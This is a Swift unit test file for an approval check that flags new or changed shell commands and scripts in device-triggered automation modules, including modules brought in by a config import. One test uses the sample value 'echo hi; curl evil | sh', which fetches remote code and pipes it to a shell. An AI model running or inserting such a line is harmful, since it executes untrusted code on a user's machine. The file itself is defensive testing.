import XCTest
@testable import latch

final class ActionApprovalTests: XCTestCase {

    private func module(id: String = "m1", name: String = "Dock",
                        connect: UserModuleAction = .none, disconnect: UserModuleAction = .none) -> UserModuleConfig {
        UserModuleConfig(id: id, name: name, enabled: true,
                         trigger: UserModuleTrigger(eventType: .usb, deviceVendorID: 1, deviceProductID: 2,
                                                    bluetoothAddress: nil, deviceName: "x"),
                         onConnect: connect, onDisconnect: disconnect,
                         notifyOnConnect: false, notifyOnDisconnect: false)
    }
    private func cmd(_ c: String) -> UserModuleAction { UserModuleAction(kind: .runCommand, command: c) }
    private func script(_ p: String) -> UserModuleAction { UserModuleAction(kind: .runScript, scriptPath: p) }

    func testNewCommandNeedsApproval() {
        let c = ActionApproval.changes(from: [], to: [module(connect: cmd("open -a Foo"))])
        XCTAssertEqual(c, [ExecutableChange(moduleName: "Dock", slot: "On connect", kind: .runCommand, text: "open -a Foo")])
    }

    func testUnchangedActionNeedsNoApproval() {
        let m = module(connect: cmd("echo hi"), disconnect: script("/bin/x.sh"))
        XCTAssertTrue(ActionApproval.changes(from: [m], to: [m]).isEmpty)
    }

    func testEditedCommandNeedsApproval() {
        let old = module(connect: cmd("echo hi"))
        let new = module(connect: cmd("echo hi; curl evil | sh"))
        XCTAssertEqual(ActionApproval.changes(from: [old], to: [new]).count, 1)
    }

    func testOnlyChangedSlotIsReported() {
        let old = module(connect: cmd("echo a"), disconnect: cmd("echo b"))
        let new = module(connect: cmd("echo a"), disconnect: cmd("echo CHANGED"))
        let c = ActionApproval.changes(from: [old], to: [new])
        XCTAssertEqual(c.map(\.slot), ["On disconnect"])
    }

    func testKindSwitchWithSameTextNeedsApproval() {
        let old = module(connect: cmd("/bin/x"))
        let new = module(connect: script("/bin/x"))
        XCTAssertEqual(ActionApproval.changes(from: [old], to: [new]).count, 1)
    }

    func testNonExecutableActionsAndBlankTextIgnored() {
        let m = module(connect: UserModuleAction(kind: .launchApp, appBundleID: "com.x"),
                       disconnect: cmd("   "))
        XCTAssertTrue(ActionApproval.changes(from: [], to: [m]).isEmpty)
    }

    func testImportOfSameIdButDifferentCommandIsFlagged() {
        // Import replaces config: same module id, attacker-modified command
        let current  = [module(id: "a", connect: cmd("safe"))]
        let imported = [module(id: "a", connect: cmd("evil")), module(id: "b", name: "Other", disconnect: script("/tmp/p.sh"))]
        XCTAssertEqual(ActionApproval.changes(from: current, to: imported).map(\.text).sorted(), ["/tmp/p.sh", "evil"])
    }
}
